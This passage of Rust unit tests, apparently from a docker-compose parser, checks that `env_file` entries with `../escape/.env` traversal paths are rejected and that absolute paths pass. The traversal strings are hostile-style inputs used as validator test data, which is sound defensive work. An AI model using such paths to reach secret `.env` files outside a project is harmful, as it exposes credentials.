        assert_eq!(paths, vec![dir.path().join("device-api/docker/prod/.env")]);
    }

    #[test]
    fn test_env_file_sequence_and_mapping_forms_validate_too() {
        let root = Path::new("/project");
        // Sequence form.
        let doc = serde_yaml::from_str(
            r#"
services:
  a:
    env_file:
      - ../escape/.env
"#,
        )
        .unwrap();
        let mut paths = Vec::new();
        assert!(collect_compose_env_file_paths_from_doc(&doc, root, root, &mut paths).is_err());

        // Mapping form ({path: ...}).
        let doc = serde_yaml::from_str(
            r#"
services:
  a:
    env_file:
      path: ../escape/.env
"#,
        )
        .unwrap();
        let mut paths = Vec::new();
        assert!(collect_compose_env_file_paths_from_doc(&doc, root, root, &mut paths).is_err());
    }

    #[test]
    fn test_absolute_env_file_is_allowed() {
        // Absolute paths are not `../` escapes; the outside-project guard
        // handles them separately.
        let root = Path::new("/project");
        let doc = serde_yaml::from_str(
            r#"
services:
  a:
    env_file: /etc/app/.env
"#,
        )
        .unwrap();
        let mut paths = Vec::new();
        collect_compose_env_file_paths_from_doc(&doc, root, root, &mut paths).unwrap();
        assert_eq!(paths, vec![PathBuf::from("/etc/app/.env")]);
    }
}
